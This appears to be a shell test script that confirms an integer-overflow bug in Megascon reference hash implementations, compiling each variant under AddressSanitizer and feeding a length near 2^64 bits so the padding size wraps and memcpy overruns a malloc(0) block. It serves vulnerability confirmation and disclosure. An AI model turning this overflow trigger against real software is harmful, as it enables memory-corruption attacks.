#!/bin/sh
# hash-18-5: hash_Fsponge and hash_sponge compute the padded size
# ((len + 8*rate) / (8*rate)) * 8*rate without an overflow check. For declared
# lengths within 8*rate bits of 2^64 it wraps to 0, malloc(0) returns a
# pointer, and memcpy copies about 2^61 bytes into it. Each reference instance
# is built with AddressSanitizer and called on a 4 KiB buffer declared as
# 2^64 - 8 bits: ASan must report the memcpy at the cited line writing past a
# 1-byte (malloc(0)) region. Control: hashing "abc" returns 0 with no report.
set -u; here=$(cd "$(dirname "$0")" && pwd); cd "${NGCC_ROOT:-$here/..}" || exit 2
ID=hash-18-5
CC=${CC:-gcc}
command -v "$CC" >/dev/null 2>&1 || { echo "SKIP $ID: no C compiler"; exit 77; }
tmp=$(mktemp -d) || exit 2
trap 'rm -rf "$tmp"' EXIT INT TERM
printf 'int main(void){return 0;}\n' > "$tmp/t.c"
"$CC" -fsanitize=address -o "$tmp/t" "$tmp/t.c" 2>/dev/null && "$tmp/t" ||
  { echo "SKIP $ID: AddressSanitizer unavailable"; exit 77; }
export ASAN_OPTIONS=detect_leaks=0:allocator_may_return_null=1:abort_on_error=0
B=hash-18/Megascon/Implementations/Reference_Implementation
n_ok=0; n_all=0
for v in 384 512 768 1024 384-XOF 512-XOF; do
  D=$B/MEGASCON-$v; n_all=$((n_all + 1))
  f=$D/CryptHash_AlgorithmInstance.c
  l1=$(grep -nF "ULL padded_input_len_bits = ((input_len_bits + rate*8) / (rate*8)) * rate*8;" "$f" | cut -d: -f1)
  l2=$(grep -nF "memcpy(padded_input, input, full_bytes);" "$f" | cut -d: -f1)
  [ -n "$l1" ] && [ -n "$l2" ] || { echo "NOT CONFIRMED $ID: $D source changed"; exit 1; }
  case $v in *XOF) bits=256 ;; *) bits=$v ;; esac
  "$CC" -O0 -g -w -fsanitize=address -U_FORTIFY_SOURCE -I"$D" -o "$tmp/w" "$here/reproduce_length_wrap.c" "$f" -lm ||
    { echo "NOT CONFIRMED $ID: $D build failed"; exit 1; }
  "$tmp/w" "$bits" wrap > "$tmp/a" 2>&1
  "$tmp/w" "$bits" abc > "$tmp/b" 2>&1
  if grep -q "CryptHash_AlgorithmInstance.c:$l2" "$tmp/a" && grep -q "0 bytes after 1-byte region" "$tmp/a" &&
     grep -qx "rc=0" "$tmp/b" && ! grep -q "ERROR: AddressSanitizer" "$tmp/b"; then
    echo "ATTACK $ID MEGASCON-$v CONFIRMED: at 2^64 - 8 bits the size at :$l1 wraps and the memcpy at :$l2 writes past a malloc(0) block; \"abc\" hashes cleanly"
    n_ok=$((n_ok + 1))
  else
    echo "NOT CONFIRMED $ID MEGASCON-$v"; sed -n 1,8p "$tmp/a"; sed -n 1,4p "$tmp/b"
  fi
done
[ $n_ok = $n_all ] || exit 1
exit 0
